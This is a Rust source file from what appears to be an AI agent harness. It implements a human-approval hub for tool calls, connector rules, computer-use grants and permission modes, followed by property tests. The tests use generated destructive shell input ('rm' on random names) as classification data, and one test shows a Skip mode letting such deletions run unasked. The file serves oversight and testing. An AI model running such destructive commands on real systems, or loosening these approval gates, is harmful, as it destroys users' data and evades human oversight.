        if !run.seat.remote() && self.run_on_its_own(run_id) {
            self.post(run_id, on_its_own_row(&label_for(tool, &input)))
                .await;
            return (Decision::Allow, None);
        }
        let seen = self
            .states
            .lock()
            .unwrap()
            .get(run_id)
            .is_some_and(|st| st.connectors_seen.contains(&key));
        if seen && policy(run.mode, Class::Connector) == Policy::Allow {
            return (Decision::Allow, None);
        }
        let label = label_for(tool, &input);
        let once = self.connector_once(run).or(capped.then_some(ONCE_CAPPED));
        let asked = self.forgotten(&id);
        let (d, unanswered, pilot_only) = self
            .ask_kept(run_id, tool, input, label.clone(), once)
            .await;
        // Under the rule set's lock, which `forget_connector` holds while it forgets: an answer given before the
        // connector was removed writes no rule and no run memory, however late this task runs after it (#1051).
        let always = self.always.lock().unwrap();
        let current = self.forgotten(&id) == asked;
        if current && d.allowed() {
            self.states
                .lock()
                .unwrap()
                .entry(run_id.into())
                .or_default()
                .connectors_seen
                .insert(key.clone());
        }
        drop(always);
        self.keep_connector_rule(run_id, &id, asked, key, d, once, pilot_only);
        (d, self.refused_why(run_id, &label, d, unanswered, false))
    }

    /// Why a connector card's yes covers that call only: a run nobody here started or is at, or one under a team
    /// workspace's cap. `None`: its "Always allow" keeps a rule.
    fn connector_once(&self, run: RunPolicy) -> Option<&'static str> {
        if run.seat.remote() {
            Some(ONCE_REMOTE)
        } else if run.seat != Seat::Attended {
            Some(ONCE_ASK)
        } else {
            None
        }
    }

    /// Keep a connector card's "Always allow" (`key`), unless the connector was removed since the card was asked
    /// (`asked`, its forget count then) or the yes covers that call only.
    #[allow(clippy::too_many_arguments)]
    fn keep_connector_rule(
        &self,
        run_id: &str,
        id: &str,
        asked: u64,
        key: String,
        d: Decision,
        once: Option<&'static str>,
        pilot_only: bool,
    ) {
        if d != Decision::AllowAlways || once.is_some() {
            return;
        }
        let rule = match self.pilot_of(run_id).filter(|_| pilot_only) {
            Some((p, _)) => pilot_rule(&p, &key),
            None => key,
        };
        // Under the rule set's lock, which `forget_connector` holds while it forgets (#1051).
        let mut always = self.always.lock().unwrap();
        let fresh = self.forgotten(id) == asked && always.insert(rule.clone());
        drop(always);
        // Saved outside the lock (the save takes the app's store lock, which a remove holds before this one); the store
        // saves no rule of a connector it no longer holds, so a remove that lands in between leaves none saved.
        if fresh {
            self.persist_rule(&rule);
        }
    }

    /// A connector send ([`Hold::Send`]): an "Always allow" for that connector's sends, of either scope, answers it in a
    /// run the person is at and no team workspace caps; otherwise it asks, and its "Always allow" keeps that rule.
    async fn request_send(
        &self,
        run_id: &str,
        tool: &str,
        input: Value,
    ) -> (Decision, Option<String>) {
        let run = self.policy_of(run_id);
        let key = rule_key(tool, &input);
        let id = input
            .get("connector")
            .and_then(Value::as_str)
            .unwrap_or_default()
            .to_owned();
        let capped = self.ws_capped(run_id);
        let ruled = self.ruled(&self.always.lock().unwrap(), run_id, &key);
        if run.seat == Seat::Attended && !capped && ruled {
            return (Decision::Allow, None);
        }
        let once = self.connector_once(run).or(capped.then_some(ONCE_CAPPED));
        let label = label_for(tool, &input);
        let asked = self.forgotten(&id);
        let (d, unanswered, pilot_only) = self
            .ask_kept(run_id, tool, input, label.clone(), once)
            .await;
        self.keep_connector_rule(run_id, &id, asked, key, d, once, pilot_only);
        (d, self.refused_why(run_id, &label, d, unanswered, false))
    }

    /// Computer use. Nobody can answer an unattended run and a peer run is someone else's prompt, so both are denied
    /// without a question. A Device run (the person's own paired computer asked for it) asks the asker instead; an app
    /// nobody granted asks in every mode, Skip included. A denied app stays denied for the run; an app the person
    /// allowed is granted for the run (never as a rule), and [`computer_policy`] decides the calls after that.
    async fn request_control(
        &self,
        run_id: &str,
        run: RunPolicy,
        tool: &str,
        input: Value,
    ) -> (Decision, Option<String>) {
        if !matches!(run.seat, Seat::Attended | Seat::Device(_)) {
            return (
                Decision::Deny,
                Some(Refusal::ModeForbids(Forbidden::ComputerUse).message()),
            );
        }
        let app = computer_app(&input);
        let action = ComputerAction::of(&input);
        let known = app.as_ref().and_then(|a| {
            self.states
                .lock()
                .unwrap()
                .get(run_id)
                .and_then(|st| st.grants.get(a).copied())
        });
        if known == Some(false) {
            let what = format!(
                "computer use{}",
                app.as_deref()
                    .map(|a| format!(" in {a}"))
                    .unwrap_or_default()
            );
            return (Decision::Deny, Some(Refusal::declined(what).message()));
        }
        let granted = known == Some(true);
        // Skip never answers a Device seat's first question for an app: the asking computer says yes, or it is a no.
        let mode = if matches!(run.seat, Seat::Device(_)) && !granted {
            Mode::Ask
        } else {
            run.mode
        };
        if computer_policy(mode, action, granted) == Policy::Allow {
            return (Decision::Allow, None);
        }
        let what = input
            .get("action")
            .and_then(Value::as_str)
            .unwrap_or("unknown action");
        // The name the person knows the app by: the product, else the app, else the grant key.
        let shown = ["product", "app"]
            .iter()
            .find_map(|k| {
                input
                    .pointer(&format!("/target/{k}"))
                    .and_then(Value::as_str)
                    .map(str::trim)
                    .filter(|s| !s.is_empty())
                    .map(String::from)
            })
            .or_else(|| app.clone());
        let label = if let Seat::Device(_) = run.seat {
            // The asker's card names the app and this computer as they know it: "Use Notepad on Home PC?".
            let host = self
                .states
                .lock()
                .unwrap()
                .get(run_id)
                .and_then(|st| st.device_host.clone())
                .unwrap_or_else(|| "this computer".into());
            format!(
                "Use {} on {host}?",
                shown.as_deref().unwrap_or("an app it did not name")
            )
        } else {
            format!(
                "{tool}: {what} in {}",
                shown.as_deref().unwrap_or("an app it did not name")
            )
        };
        // Full autonomy (autonomy-2): approved and logged like the main path; the app is granted for the run.
        let (d, unanswered, interrupted) =
            if run.seat == Seat::Attended && self.run_on_its_own(run_id) {
                self.post(run_id, on_its_own_row(&label)).await;
                (Decision::Allow, false, false)
            } else {
                let (_, d, unanswered, interrupted, _) = self
                    .ask_with(run_id, tool, input, label.clone(), Some(ONCE_CONTROL))
                    .await;
                (d, unanswered, interrupted)
            };
        // A question the take-over answered says nothing about the app: it is neither granted nor denied.
        if interrupted {
            return (d, self.refused_why(run_id, &label, d, unanswered, true));
        }
        // Only the first question for an app grants or denies it; a no to one action in a granted app is that action.
        if let (Some(app), false) = (app, granted) {
            self.states
                .lock()
                .unwrap()
                .entry(run_id.into())
                .or_default()
                .grants
                .insert(app, d.allowed());
        }
        (d, self.refused_why(run_id, &label, d, unanswered, false))
    }

    /// Put a question to the human (the UI and the run's chat) and wait for the answer. Deny when nobody can be asked.
    /// With `once`, an "Always allow" answer is a yes for this call only. Also says whether nobody answered (the hold ran
    /// out, or nobody could be asked).
    async fn ask(
        &self,
        run_id: &str,
        tool: &str,
        input: Value,
        label: String,
        once: bool,
    ) -> (Decision, bool) {
        let (d, unanswered, _) = self
            .ask_kept(run_id, tool, input, label, once.then_some(ONCE_ASK))
            .await;
        (d, unanswered)
    }

    /// [`ask`](Self::ask) with why a yes covers this call only (`None`: an "Always allow" keeps a rule), also returning
    /// the scope picked on the card (true: this Pilot only).
    async fn ask_kept(
        &self,
        run_id: &str,
        tool: &str,
        input: Value,
        label: String,
        once: Option<&'static str>,
    ) -> (Decision, bool, bool) {
        let (_, d, unanswered, _, pilot_only) =
            self.ask_with(run_id, tool, input, label, once).await;
        (d, unanswered, pilot_only)
    }

    /// [`ask`](Self::ask), also returning the question's id.
    async fn ask_with(
        &self,
        run_id: &str,
        tool: &str,
        input: Value,
        label: String,
        once: Option<&'static str>,
    ) -> (String, Decision, bool, bool, bool) {
        let id = format!("ap{}", self.seq.fetch_add(1, Ordering::Relaxed));
        let control = is_computer_tool(tool);
        let seat = self.policy_of(run_id).seat;
        if seat == Seat::Declining {
            let mut kept = self.declined.lock().unwrap();
            kept.push((run_id.to_string(), label));
            // A run that never ends its card would otherwise keep these for ever.
            let over = kept.len().saturating_sub(DECLINED_KEPT);
            kept.drain(..over);
            return (id, Decision::Deny, true, false, false);
        }
        let hold = match seat {
            Seat::Held(ms) | Seat::Device(ms) => Some(ms.get()),
            _ => None,
        };
        let started_at = tokio::time::Instant::now();
        let deadline = hold.map(|ms| started_at + std::time::Duration::from_millis(ms));
        let deadline_ms = hold.map(|ms| epoch_ms() + ms as i64);
        let (tx, rx) = oneshot::channel();
        let req = ApprovalRequest {
            id: id.clone(),
            run_id: run_id.into(),
            tool: tool.into(),
            label,
            input,
        };
        self.questions.lock().unwrap().insert(
            id[2..].parse().unwrap(),
            Question {
                request: req.clone(),
                deadline,
                control,
                phase: QuestionPhase::Waiting(tx),
                once,
            },
        );
        let _clean = AskCleanup {
            hub: self,
            id: id.clone(),
        };
        let (d, unanswered, interrupted) = self
            .ask_wait(req, once.is_some(), hold, deadline, deadline_ms, rx)
            .await;
        // The narrower scope unless the card picked every Pilot ([`keep_rule`](Self::keep_rule) keeps a run with no
        // Pilot's rule for every Pilot either way).
        let pilot_only = self.scopes.lock().unwrap().remove(&id).unwrap_or(true);
        (id, d, unanswered, interrupted, pilot_only)
    }

    #[allow(clippy::too_many_arguments)]
    async fn ask_wait(
        &self,
        req: ApprovalRequest,
        once: bool,
        hold: Option<u64>,
        deadline: Option<tokio::time::Instant>,
        deadline_ms: Option<i64>,
        mut rx: oneshot::Receiver<Answer>,
    ) -> (Decision, bool, bool) {
        let id = req.id.clone();
        let run_id = &req.run_id;
        if let Some(deadline_ms) = deadline_ms {
            self.held_event(HeldEvent::Asked {
                request: req.clone(),
                deadline_ms,
            });
        }
        let sink = self.sink(run_id);
        // A sub-agent's question shows in its own thread and in its lead's chat (where the person is); either answers it.
        let above = self.ancestor_sinks(run_id);
        let asked = AgentEvent::Approval {
            id: id.clone(),
            label: req.label.clone(),
            tool: req.tool.clone(),
            input: req.input.clone(),
        };
        let already_expired = deadline.is_some_and(|at| tokio::time::Instant::now() >= at);
        let (got, timed_out, interrupted) = if already_expired {
            self.expire_pending(&id, &mut rx)
        } else {
            let awaiting_answer = async {
                // The run's chats hear the question before the person can answer it: once the answer is in, the wait
                // below stops sending, and a room would hear the answer to a question it never saw. Only a sink that
                // is full waits, and then races the answer (a held question must not stall on a stalled chat).
                let mut sink_delivered = false;
                let mut full = Vec::new();
                for s in sink.iter().chain(above.iter()) {
                    match s.try_send(asked.clone()) {
                        Ok(()) => sink_delivered = true,
                        Err(mpsc::error::TrySendError::Full(_)) => full.push(s),
                        Err(mpsc::error::TrySendError::Closed(_)) => {}
                    }
                }
                let mut delivered = self.asks.send(req).is_ok();
                if !delivered && sink.is_none() && above.is_empty() && hold.is_none() {
                    self.questions
                        .lock()
                        .unwrap()
                        .remove(&id[2..].parse::<u64>().unwrap());
                    // Nobody could be asked: unanswered, like a hold that ran out (no hold here, so no held event).
                    return (Decision::Deny, true, false);
                }
                let delivery = async {
                    for s in full {
                        if s.send(asked.clone()).await.is_ok() {
                            sink_delivered = true;
                        }
                    }
                    sink_delivered
                };
                tokio::pin!(delivery);
                let sink_delivered = tokio::select! {
                    biased;
                    answer = &mut rx => {
                        return match answer {
                            Ok(answer) => (answer.decision, answer.timed_out, answer.interrupted),
                            Err(_) => (Decision::Deny, false, false),
                        };
                    }
                    ok = &mut delivery => ok,
                };
                delivered |= sink_delivered;
                if !delivered && hold.is_none() {
                    // Every attached sink was closed too: fail closed instead of waiting forever.
                    return self.expire_pending(&id, &mut rx);
                }
                match (&mut rx).await {
                    Ok(answer) => (answer.decision, answer.timed_out, answer.interrupted),
                    Err(_) => (Decision::Deny, false, false),
                }
            };
            match deadline {
                Some(deadline) => match tokio::time::timeout_at(deadline, awaiting_answer).await {
                    Ok(result) => result,
                    Err(_) => {
                        // Remove it before returning: respond() can no longer accept an answer that
                        // arrived after the deadline, even if output delivery was what stalled.
                        self.expire_pending(&id, &mut rx)
                    }
                },
                None => awaiting_answer.await,
            }
        };
        let d = match got {
            Decision::AllowAlways if once || hold.is_some() => Decision::Allow,
            d => d,
        };
        if hold.is_some() {
            self.held_event(HeldEvent::Resolved {
                id: id.clone(),
                decision: d,
                timed_out,
            });
            // The held row is now durably resolved. Clear the live-request indexes before
            // awaiting chat delivery, which may remain blocked until the consumer reconnects.
            self.questions
                .lock()
                .unwrap()
                .remove(&id[2..].parse::<u64>().unwrap());
        }
        for s in sink.iter().chain(above.iter()) {
            let _ = s
                .send(AgentEvent::ApprovalResolved {
                    id: id.clone(),
                    decision: d,
                })
                .await;
        }
        (d, timed_out, interrupted)
    }

    /// Resolve the expiry boundary under the same lock as `respond`: an answer claimed before
    /// the deadline must be visible in the receiver before expiry can remove the pending entry.
    fn expire_pending(
        &self,
        id: &str,
        rx: &mut oneshot::Receiver<Answer>,
    ) -> (Decision, bool, bool) {
        let mut questions = self.questions.lock().unwrap();
        let received = rx.try_recv();
        questions.remove(&id[2..].parse::<u64>().unwrap());
        match received {
            Ok(answer) => (answer.decision, answer.timed_out, answer.interrupted),
            Err(_) => (Decision::Deny, true, false),
        }
    }

    /// Answer a pending question. Returns false if it was unknown or already answered.
    pub fn respond(&self, id: &str, d: Decision) -> bool {
        let Ok(key) = id.strip_prefix("ap").unwrap_or("").parse::<u64>() else {
            return false;
        };
        let mut questions = self.questions.lock().unwrap();
        if !questions
            .get(&key)
            .is_some_and(|q| q.request.id == id && matches!(q.phase, QuestionPhase::Waiting(_)))
        {
            return false;
        }
        let question = questions.remove(&key).unwrap();
        let QuestionPhase::Waiting(sender) = question.phase else {
            unreachable!()
        };
        let expired = question
            .deadline
            .is_some_and(|deadline| tokio::time::Instant::now() >= deadline);
        let sent = sender
            .send(Answer {
                decision: if expired { Decision::Deny } else { d },
                timed_out: expired,
                interrupted: false,
            })
            .is_ok();
        sent && !expired
    }
    /// The questions still waiting, with what each asked (oldest id first).
    pub fn pending_requests(&self) -> Vec<ApprovalRequest> {
        self.questions
            .lock()
            .unwrap()
            .values()
            .filter(|q| matches!(q.phase, QuestionPhase::Waiting(_)))
            .map(|q| q.request.clone())
            .collect()
    }
    pub fn pending_ids(&self) -> Vec<String> {
        self.pending_requests().into_iter().map(|q| q.id).collect()
    }

    /// The person took over the screen: every computer-use question still waiting is answered no, and none of those
    /// answers grants or denies an app. Returns how many were waiting.
    pub fn deny_control(&self) -> usize {
        let mut questions = self.questions.lock().unwrap();
        let mut n = 0;
        for q in questions.values_mut() {
            if !q.control || !matches!(q.phase, QuestionPhase::Waiting(_)) {
                continue;
            }
            let QuestionPhase::Waiting(sender) =
                std::mem::replace(&mut q.phase, QuestionPhase::Interrupted)
            else {
                unreachable!()
            };
            let expired = q
                .deadline
                .is_some_and(|deadline| tokio::time::Instant::now() >= deadline);
            if sender
                .send(Answer {
                    decision: Decision::Deny,
                    timed_out: expired,
                    interrupted: !expired,
                })
                .is_ok()
                && !expired
            {
                n += 1;
            }
        }
        n
    }

    /// Serve approval requests from `seqd mcp-approve` processes on a Unix socket.
    /// Wire format: one JSON line in `{"run","tool","input"}` (at most [`crate::ipc::REQUEST_LINE_MAX`]
    /// bytes), one JSON line out `{"decision", "why"}` — `why` is the refusal's message on a deny
    /// (an old reader ignores it). A `run` the hub never registered is refused at once: the wire is
    /// not where a seat is claimed.
    pub fn listen(
        self: &Arc<Self>,
        path: &std::path::Path,
    ) -> std::io::Result<tokio::task::JoinHandle<()>> {
        let l = crate::ipc::bind(path)?;
        let hub = self.clone();
        Ok(tokio::spawn(async move {
            while let Ok((r, mut w)) = l.accept().await {
                let hub = hub.clone();
                tokio::spawn(async move {
                    let mut r = tokio::io::BufReader::new(r);
                    while let Some(l) =
                        crate::ipc::bounded_line(&mut r, crate::ipc::REQUEST_LINE_MAX).await
                    {
                        let v: Value = crate::json_from_str(&l).unwrap_or_default();
                        let s = |k: &str| {
                            v.get(k)
                                .and_then(Value::as_str)
                                .unwrap_or_default()
                                .to_string()
                        };
                        let (d, why) = if !hub.has_policy(&s("run")) {
                            (Decision::Deny, Some(Refusal::RelayNotAccepted.message()))
                        } else {
                            hub.request_why(
                                &s("run"),
                                &s("tool"),
                                v.get("input").cloned().unwrap_or(Value::Null),
                            )
                            .await
                        };
                        let out = format!("{}\n", json!({ "decision": d, "why": why }));
                        if w.write_all(out.as_bytes()).await.is_err() {
                            break;
                        }
                    }
                });
            }
        }))
    }
}

mod mcp;
pub use mcp::{
    ask_over_socket, ask_over_socket_why, claude_mcp_config, claude_prompt_tool, serve_mcp_stdio,
    MCP_SERVER, MCP_TOOL,
};

#[cfg(test)]
mod tests {
    use super::*;
    use proptest::prelude::*;

    /// An app's hub refuses a question from a run no start seated, with one sentence, where a library hub judges it at
    /// its default mode (Full access here). Control: the same run seated on the app's hub is judged as before.
    #[tokio::test]
    async fn an_apps_hub_refuses_a_run_no_start_seated() {
        let ls = || json!({ "command": "ls" });
        let (app, _asks) = ApprovalHub::new(Mode::Skip);
        app.refuse_unseated();
        assert_eq!(
            app.request_why("never", "Bash", ls()).await,
            (Decision::Deny, Some(Refusal::Unseated.message()))
        );
        app.set_run_mode("seated", Mode::Skip);
        assert_eq!(app.request("seated", "Bash", ls()).await, Decision::Allow);
        let (library, _asks) = ApprovalHub::new(Mode::Skip);
        assert_eq!(
            library.request("never", "Bash", ls()).await,
            Decision::Allow,
            "a library hub"
        );
    }

    #[test]
    fn run_policy_seat_sequences_preserve_invariants() {
        let modes = [Mode::Ask, Mode::Auto, Mode::Skip];
        for mode in modes {
            let (hub, _) = ApprovalHub::new(mode);
            for seat in 0..6 {
                match seat {
                    0 => hub.set_run_mode("a", mode),
                    1 => hub.set_run_peer("a", mode),
                    2 => hub.set_run_unattended("a"),
                    3 => hub.set_run_held_with_mode("a", 10, mode),
                    4 => hub.set_run_declining("a", mode),
                    _ => hub.set_run_device("a", mode, 10, None),
                }
                hub.inherit_run("a", "b");
                assert_eq!(hub.policy_of("a"), hub.policy_of("b"));
                let before = hub.policy_of("a");
                for next in modes {
                    hub.set_mode(next);
                    assert_eq!(
                        hub.run_mode("a"),
                        if seat == 0 { next } else { before.mode }
                    );
                }
            }
        }
        for seed in 0..27 {
            let (hub, _) = ApprovalHub::new(modes[seed % 3]);
            hub.set_run_declining("a", modes[seed % 3]);
            for step in 0..120 {
                for run in ["a", "b", "c"] {
                    let p = hub.policy_of(run);
                    assert!(!hub.is_declining(run) || !hub.is_held(run));
                    assert!(!hub.is_held(run) || hub.is_unattended(run));
                    assert!(!hub.is_peer(run) || !hub.is_unattended(run));
                    assert_eq!(p.mode, effective_mode(p.mode, p.ceiling));
                }
                let run = ["a", "b", "c"][(seed + step / 8) % 3];
                let mode = modes[(seed / 3 + step / 24) % 3];
                let before = hub.policy_of(run);
                let target = ["b", "c", "a"][(seed + step / 8) % 3];
                match step % 8 {
                    0 => {
                        hub.set_mode(mode);
                        let after = hub.policy_of(run);
                        assert_eq!(after.seat, before.seat);
                        assert_eq!(
                            after.mode,
                            if before.seat == Seat::Attended {
                                effective_mode(mode, before.ceiling)
                            } else {
                                before.mode
                            }
                        );
                    }
                    1 => hub.set_run_mode(run, mode),
                    2 => hub.set_run_unattended(run),
                    3 => hub.set_run_peer(run, mode),
                    4 => hub.set_run_held(run, ((step / 8) % 3) as u64),
                    5 => hub.set_run_declining(run, mode),
                    6 => hub.set_run_ceiling(run, mode),
                    _ => hub.inherit_run(run, target),
                }
                if step % 8 == 7 {
                    assert_eq!(hub.policy_of(target), before);
                } else if step % 8 != 6 {
                    assert_eq!(hub.policy_of(run).ceiling, before.ceiling);
                }
                let seat = hub.policy_of(run).seat;
                match step % 8 {
                    1 => assert_eq!(seat, Seat::Attended),
                    2 => assert_eq!(seat, Seat::Unattended),
                    3 => assert_eq!(seat, Seat::Peer),
                    4 => assert_eq!(
                        seat,
                        Seat::Held(NonZeroU64::new((((step / 8) % 3) as u64).max(1)).unwrap())
                    ),
                    5 => assert_eq!(seat, Seat::Declining),
                    _ => {}
                }
            }
        }
    }

    proptest! {
        #[test]
        fn approval_hub_unattended_and_peer_control_calls_fail_closed(
            action in prop::sample::select(vec!["screenshot", "click"]),
            app in "[a-zA-Z0-9]{1,12}",
        ) {
            let runtime = tokio::runtime::Builder::new_current_thread().enable_time().build().unwrap();
            runtime.block_on(async {
                let (hub, mut asks) = ApprovalHub::new(Mode::Skip);
                hub.set_run_unattended("unattended");
                hub.set_run_peer("peer", Mode::Skip);
                for run in ["unattended", "peer"] {
                    for harness in [false, true] {
                        let call = cu(action, &app);
                        let decision = tokio::time::timeout(std::time::Duration::from_secs(1), async {
                            if harness {
                                hub.harness_request(run, CU, call).await
                            } else {
                                hub.request(run, CU, call).await
                            }
                        }).await.expect("control request timed out");
                        prop_assert_eq!(decision, Decision::Deny);
                        prop_assert!(asks.try_recv().is_err());
                        prop_assert!(hub.pending_ids().is_empty());
                        prop_assert!(hub.pending_requests().is_empty());
                    }
                }
                Ok(())
            })?;
        }

        #[test]
        fn approval_hub_skip_generated_safe_commands_allow_without_cards(name in "[a-zA-Z0-9]{1,12}") {
            let runtime = tokio::runtime::Builder::new_current_thread().enable_all().build().unwrap();
            runtime.block_on(async {
                let input = bash(&format!("echo {name}"));
                for harness in [false, true] {
                    let (hub, mut asks) = ApprovalHub::new(Mode::Skip);
                    let decision = tokio::time::timeout(std::time::Duration::from_secs(1), async {
                        if harness {
                            hub.harness_request("s", "Bash", input.clone()).await
                        } else {
                            hub.request("s", "Bash", input.clone()).await
                        }
                    }).await.expect("safe command must finish promptly");
                    assert_eq!(decision, Decision::Allow);
                    assert!(asks.try_recv().is_err());
                }
            });
        }

        #[test]
        fn approval_hub_skip_generated_destructive_commands_run_without_asking(name in "[a-zA-Z0-9]{1,12}") {
            let runtime = tokio::runtime::Builder::new_current_thread().enable_all().build().unwrap();
            runtime.block_on(async {
                let input = bash(&format!("rm {name}"));
                for harness in [false, true] {
                    let (hub, mut asks) = ApprovalHub::new(Mode::Skip);
                    let decision = if harness {
                        hub.harness_request("s", "Bash", input.clone()).await
                    } else {
                        hub.request("s", "Bash", input.clone()).await
                    };
                    assert_eq!(decision, Decision::Allow);
                    assert!(asks.try_recv().is_err());
                }
            });
        }

        #[test]
        fn approval_policy_ask_matrix(mode in Just(Mode::Ask), class in prop::sample::select(vec![Class::Read, Class::Edit, Class::SafeTerm, Class::Term, Class::Web, Class::Destructive, Class::Control, Class::Connector])) {
            let expected = if matches!(class, Class::Read) {
                Policy::Allow
            } else {
                Policy::Ask
            };
            prop_assert_eq!(policy(mode, class), expected);
        }

        #[test]
        fn approval_policy_edits_matrix(mode in Just(Mode::Edits), class in prop::sample::select(vec![Class::Read, Class::Edit, Class::SafeTerm, Class::Term, Class::Web, Class::Destructive, Class::Control, Class::Connector])) {
            let expected = if matches!(class, Class::Read | Class::Edit) {
                Policy::Allow
            } else {
                Policy::Ask
            };
            prop_assert_eq!(policy(mode, class), expected);
        }

        #[test]
        fn approval_policy_auto_matrix(mode in Just(Mode::Auto), class in prop::sample::select(vec![Class::Read, Class::Edit, Class::SafeTerm, Class::Term, Class::Web, Class::Destructive, Class::Control, Class::Connector])) {
            let expected = if matches!(class, Class::Read | Class::Edit | Class::SafeTerm) {
                Policy::Allow
            } else {
                Policy::Ask
            };
            prop_assert_eq!(policy(mode, class), expected);
        }

        #[test]
        fn approval_policy_skip_matrix(mode in Just(Mode::Skip), class in prop::sample::select(vec![Class::Read, Class::Edit, Class::SafeTerm, Class::Term, Class::Web, Class::Destructive, Class::Control, Class::Connector])) {
            let expected = if matches!(class, Class::Read | Class::Edit | Class::SafeTerm | Class::Term | Class::Web | Class::Connector) {
                Policy::Allow
            } else {
                Policy::Ask
            };
            prop_assert_eq!(policy(mode, class), expected);
        }

        #[test]
        fn approval_policy_generated_reads_are_allowed_in_all_modes(name in "[a-zA-Z0-9]{1,12}") {
            let class = classify("Read", &json!({"file_path": name}));
            prop_assert_eq!(class, Class::Read);
            for mode in [Mode::Ask, Mode::Edits, Mode::Auto, Mode::Skip] {
                prop_assert_eq!(policy(mode, class), Policy::Allow);
            }
        }

        #[test]
        fn approval_policy_generated_destructive_calls_ask_in_all_modes(name in "[a-zA-Z0-9]{1,12}") {
            let class = classify("Bash", &bash(&format!("rm {name}")));
            prop_assert_eq!(class, Class::Destructive);
            for mode in [Mode::Ask, Mode::Edits, Mode::Auto, Mode::Skip] {
                prop_assert_eq!(policy(mode, class), Policy::Ask);
            }
        }

        #[test]
        fn approval_policy_generated_safe_terminal_calls_follow_mode(name in "[a-zA-Z0-9]{1,12}") {
            let class = classify("Bash", &bash(&format!("echo {name}")));
            prop_assert_eq!(class, Class::SafeTerm);
            prop_assert_eq!(policy(Mode::Ask, class), Policy::Ask);
            prop_assert_eq!(policy(Mode::Auto, class), Policy::Allow);
            prop_assert_eq!(policy(Mode::Skip, class), Policy::Allow);
        }
    }

    fn bash(c: &str) -> Value {
        json!({ "command": c })
    }
    #[test]
    fn a_setup_ceiling_survives_the_mode_switch_and_passes_to_children() {
        let (hub, _rx) = ApprovalHub::new(Mode::Skip);
        hub.set_run_ceiling("r", Mode::Ask);
        assert_eq!(hub.run_mode("r"), Mode::Ask);
        hub.set_mode(Mode::Skip);
        assert_eq!(hub.run_mode("r"), Mode::Ask, "set_mode must not raise it");
        hub.set_run_mode("r", Mode::Skip);
        assert_eq!(
            hub.run_mode("r"),
            Mode::Ask,
            "set_run_mode must not raise it"
        );
        hub.set_run_setup_tools("r", "Reviewer", Some(vec!["Read".into()]));
        hub.inherit_run("r", "kid");
        hub.set_mode(Mode::Skip);
        assert_eq!(hub.run_mode("kid"), Mode::Ask);
        assert!(
            hub.setup_tool_denial("kid", "Bash").is_some(),
            "the child keeps the list"
        );
        assert!(hub.setup_tool_denial("kid", "Read").is_none());
    }
    /// A setup list that leaves out `browser` or `computer` also stops the agent asking to switch them on, and the
    /// setup's tools reach the spawn.
    #[tokio::test]
    async fn request_tools_honours_the_setup_list() {
        let (hub, _rx) = ApprovalHub::new(Mode::Skip);
        assert_eq!(hub.run_setup_tools("r"), None);
        hub.set_run_setup_tools("r", "Reviewer", Some(vec!["Read".into(), "browser".into()]));
        assert_eq!(
            hub.run_setup_tools("r"),
            Some(vec!["Read".to_string(), "browser".to_string()])
        );
        assert_eq!(hub.request_tools("r", "computer").await, Decision::Deny);
        assert!(!hub.run_tool_on("r", "computer"));
        assert_eq!(hub.request_tools("r", "browser").await, Decision::Allow);
        assert!(hub.run_tool_on("r", "browser"));
        hub.set_run_setup_tools("r", "Reviewer", Some(vec!["Read".into()]));
        assert_eq!(hub.request_tools("r", "browser").await, Decision::Deny);
    }
    /// A Pilot's own harness tools (its memory, the workspace's chats, its team) are not a capability chip: a setup list
    /// made of chips (Files, Terminal) never refuses them, while the mode still judges them. The "allows nothing"
    /// sentinel still refuses everything (a plain hello was once refused with "The setup h does not allow the tool
    /// mcp__seq__workspace").
    #[test]
    fn a_setup_list_never_refuses_the_pilots_own_harness_tools() {
        let (hub, _rx) = ApprovalHub::new(Mode::Skip);
        let files: Vec<String> = ["Read", "Grep", "Edit", "Write"]
            .iter()
            .map(|s| s.to_string())
            .collect();
        hub.set_run_setup_tools("r", "h", Some(files));
        for own in [
            "mcp__seq__workspace",
            "mcp__seq__chats",
            "mcp__seq__memory",
            "mcp__seq__memory_read",
            "mcp__seq__memory_write",
            TEAM,
            TEAMMATE_MEMORY,
        ] {
            assert!(
                hub.setup_tool_denial("r", own).is_none(),
                "{own} is the Pilot's own"
            );
        }
        assert!(
            hub.setup_tool_denial("r", "Bash").is_some(),
            "a chip it lacks is still refused"
        );
        assert!(
            hub.setup_tool_denial("r", "mcp__seq__browser").is_some(),
            "browser is a chip, not the Pilot's own"
        );
        hub.set_run_setup_tools("none", "Nothing", Some(vec![NO_TOOL.to_string()]));
        assert!(
            hub.setup_tool_denial("none", "mcp__seq__workspace")
                .is_some(),
            "the allows-nothing list allows nothing"
        );
    }
    /// A second setup list narrows the first: a child of a restricted lead never ends with a wider list, and a setup with
    /// no list keeps the inherited one. Lists that share no tool allow none.
    #[test]
    fn a_setup_list_only_narrows_an_inherited_one() {
        let (hub, _rx) = ApprovalHub::new(Mode::Ask);
        let list = |t: &[&str]| Some(t.iter().map(|s| s.to_string()).collect::<Vec<_>>());
        // The lead is a registered run: a child of one with no policy gets none.
        hub.set_run_mode("lead", Mode::Ask);
        hub.set_run_setup_tools("lead", "Lead", list(&["Read"]));
        hub.inherit_run("lead", "none");
        hub.set_run_setup_tools("none", "Kid", None);
        assert!(hub.setup_tool_denial("none", "Bash").is_some());
        assert!(hub.setup_tool_denial("none", "Read").is_none());
        hub.inherit_run("lead", "wider");
        hub.set_run_setup_tools("wider", "Kid", list(&["Read", "Bash"]));
        assert!(hub.setup_tool_denial("wider", "Bash").is_some());
        assert!(hub.setup_tool_denial("wider", "read").is_none());
        hub.set_run_setup_tools("two", "Lead", list(&["Read", "Bash"]));
        hub.set_run_setup_tools("two", "Kid", list(&["bash", "Grep"]));
        assert!(hub.setup_tool_denial("two", "Bash").is_none());
        assert!(hub.setup_tool_denial("two", "Read").is_some());
        assert!(hub.setup_tool_denial("two", "Grep").is_some());
        hub.set_run_setup_tools("apart", "Lead", list(&["Read"]));
        hub.set_run_setup_tools("apart", "Kid", list(&["Bash"]));
        assert!(hub.setup_tool_denial("apart", "Read").is_some());
        assert!(hub.setup_tool_denial("apart", "Bash").is_some());
        assert!(
            hub.run_setup_tools("apart").is_some_and(|t| !t.is_empty()),
            "an empty result must not read as no limit"
        );
        // No list on either side: no limit.
        hub.set_run_setup_tools("free", "Anyone", None);
        assert!(hub.setup_tool_denial("free", "Bash").is_none());
    }
    /// A setup ceiling is the lower of every one set, and every way of marking a run keeps it.
    #[test]
    fn a_ceiling_only_goes_down_and_every_run_marker_keeps_it() {
        let (hub, _rx) = ApprovalHub::new(Mode::Skip);
        hub.set_run_ceiling("c", Mode::Ask);
        hub.set_run_ceiling("c", Mode::Skip);
        hub.set_mode(Mode::Skip);
        assert_eq!(
            hub.run_mode("c"),
            Mode::Ask,
            "a looser ceiling must not replace Ask"
